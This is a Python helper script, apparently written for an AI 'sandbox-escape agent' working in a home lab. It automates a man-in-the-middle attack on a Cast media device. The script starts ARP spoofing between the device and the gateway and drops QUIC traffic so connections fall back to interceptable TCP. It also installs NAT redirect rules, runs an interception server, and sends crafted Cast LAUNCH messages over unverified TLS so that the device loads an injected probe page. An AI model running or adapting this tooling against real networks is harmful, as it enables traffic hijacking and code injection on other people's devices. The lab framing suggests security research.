#!/usr/bin/env python3
"""Night helper for the sandbox-escape agent (runs on the server).

Usage:
  python3 deliver.py checkup
  python3 deliver.py <probe.html> [appId] [wait_s] [tries]
  python3 deliver.py stop        (stop all cast apps)

It makes sure the MITM lab is armed (container, arpspoof, UDP/443 drop, NAT rules,
mitm_server), copies the probe to ~/hackoogle-mini-lab/probe.html, LAUNCHes the app
(stopping previous sessions / rotating app ids on retries) and prints the PROBE-LOG
lines that appeared in ~/hackoogle-mini-lab/logs/mitm.log.
"""
import os
import re
import shutil
import subprocess
import sys
import time

LAB = "/home/ilya/hackoogle-mini-lab"
LOG = os.path.join(LAB, "logs", "mitm.log")
sys.path.insert(0, "/home/ilya/speaker-panel")


def sh(cmd, timeout=60):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
    except subprocess.TimeoutExpired:
        return subprocess.CompletedProcess(cmd, 1, "", "timeout")


def checkup(verbose=True):
    out = []
    running = sh('docker ps --filter name=hackoogle-mitm --format "{{.Names}}"').stdout.strip()
    if not running:
        sh("docker start hackoogle-mitm")
        time.sleep(4)
        out.append("started container hackoogle-mitm")
    r = sh("docker exec hackoogle-mitm bash -c 'pgrep -c arpspoof'").stdout.strip()
    n_arp = int(r) if r.isdigit() else 0
    if n_arp < 2:
        sh('docker exec hackoogle-mitm bash -c "nohup arpspoof -i wlp1s0 -t 192.168.0.129 192.168.0.1 >/dev/null 2>&1 & nohup arpspoof -i wlp1s0 -t 192.168.0.1 192.168.0.129 >/dev/null 2>&1 &"')
        out.append("(re)started arpspoof")
    r = sh("docker exec hackoogle-mitm iptables -C FORWARD -s 192.168.0.129/32 -p udp --dport 443 -j DROP 2>/dev/null").returncode
    if r != 0:
        sh("docker exec hackoogle-mitm iptables -I FORWARD -s 192.168.0.129/32 -p udp --dport 443 -j DROP")
        out.append("added UDP/443 DROP rule")
    r = sh("docker exec hackoogle-mitm bash -c 'iptables -t nat -S PREROUTING | grep -c 192.168.0.129'").stdout.strip()
    n_nat = int(r) if r.isdigit() else 0
    if n_nat == 0:
        # entrypoint normally starts run_mitm.sh; if not, start it in background
        sh('docker exec -d hackoogle-mitm bash -c "nohup bash /work/run_mitm.sh > /work/logs/run.log 2>&1 &"')
        time.sleep(3)
        out.append("started run_mitm.sh (NAT rules were missing)")
    r = sh("docker exec hackoogle-mitm bash -c 'pgrep -f mitm_server.py | head -1'").stdout.strip()
    if not r:
        sh('docker exec -d hackoogle-mitm bash -c "cd /work && nohup python3 /work/mitm_server.py >> /work/logs/server.out 2>&1 &"')
        time.sleep(1.5)
        out.append("(re)started mitm_server.py")
    info = sh("curl -s -m 4 http://192.168.0.129:8008/setup/eureka_info").stdout
    up = "?"
    m = re.search(r'"uptime":\s*([0-9.]+)', info)
    if m:
        up = str(round(float(m.group(1))))
    if verbose:
        for x in out:
            print("[checkup]", x)
        print("[checkup] device uptime:", up, "| arpspoof:", sh("docker exec hackoogle-mitm bash -c 'pgrep -c arpspoof'").stdout.strip(),
              "| nat rules:", sh("docker exec hackoogle-mitm bash -c 'iptables -t nat -S PREROUTING | grep -c 192.168.0.129'").stdout.strip())
    return up


def stop_all():
    try:
        import cast
        c = cast.CastDevice("192.168.0.129")
        st = c.status(1.0)
        for a in st.get("apps", []):
            c.stop(a.get("sessionId"))
            print("stopped", a.get("appId"))
        c.close()
    except Exception as e:
        print("stop_all err:", e)


def launch(app):
    import ssl, socket, json, struct
    def varint(n):
        o = b""
        while True:
            b = n & 0x7F
            n >>= 7
            if n:
                o += bytes([b | 0x80])
            else:
                return o + bytes([b])
    def fld(num, wt, p):
        return varint((num << 3) | wt) + p
    def cstr(x):
        b = x.encode()
        return varint(len(b)) + b
    def cm(src, dst, ns, payload):
        return fld(1, 0, varint(0)) + fld(2, 2, cstr(src)) + fld(3, 2, cstr(dst)) + fld(4, 2, cstr(ns)) + fld(5, 0, varint(0)) + fld(6, 2, cstr(payload))
    s = socket.create_connection(("192.168.0.129", 8009), timeout=5)
    ss = ssl._create_unverified_context().wrap_socket(s, server_hostname="192.168.0.129")
    m = cm("sender-0", "receiver-0", "urn:x-cast:com.google.cast.tp.connection", json.dumps({"type": "CONNECT"}))
    ss.sendall(struct.pack(">I", len(m)) + m)
    m = cm("sender-0", "receiver-0", "urn:x-cast:com.google.cast.receiver", json.dumps({"type": "LAUNCH", "appId": app, "requestId": 777}))
    ss.sendall(struct.pack(">I", len(m)) + m)
    time.sleep(1.0)
    ss.close()


def lines(path):
    if not os.path.exists(path):
        return []
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        return f.readlines()


def deliver(probe, app="CC1AD845", wait_s=12, tries=4):
    if probe and probe != "-":
        shutil.copy(probe, os.path.join(LAB, "probe.html"))
        print("copied", probe, "->", os.path.join(LAB, "probe.html"))
    for i in range(1, tries + 1):
        appid = app if (i % 2 == 1) else ("37F83649" if app != "37F83649" else "CC1AD845")
        n0 = len(lines(LOG))
        if i > 1:
            stop_all()
            time.sleep(1.5)
        launch(appid)
        print("== attempt %d/%d: launched %s, waiting %ds" % (i, tries, appid, wait_s))
        time.sleep(wait_s)
        new = lines(LOG)[n0:]
        posts = [l.rstrip() for l in new if "PROBE-LOG" in l]
        got = False
        for l in posts:
            print(l[:400])
            if "-start" in l or "start\"" in l:
                got = True
        if got:
            print("== START seen -> probe executed (attempt %d)" % i)
            return 0
        print("== no PROBE-LOG start this attempt")
    print("== FAILED to get the probe to execute after %d tries." % tries)
    print("   -> device probably stuck (needs power cycle) or page cache is stale.")
    print("   -> you can continue with other work and retry this script in a few minutes.")
    return 1


if __name__ == "__main__":
    if len(sys.argv) < 2 or sys.argv[1] == "checkup":
        checkup(True)
        sys.exit(0)
    if sys.argv[1] == "stop":
        stop_all()
        sys.exit(0)
    probe = sys.argv[1]
    app = sys.argv[2] if len(sys.argv) > 2 else "CC1AD845"
    wait = int(sys.argv[3]) if len(sys.argv) > 3 else 12
    tries = int(sys.argv[4]) if len(sys.argv) > 4 else 4
    checkup(True)
    sys.exit(deliver(probe, app, wait, tries))
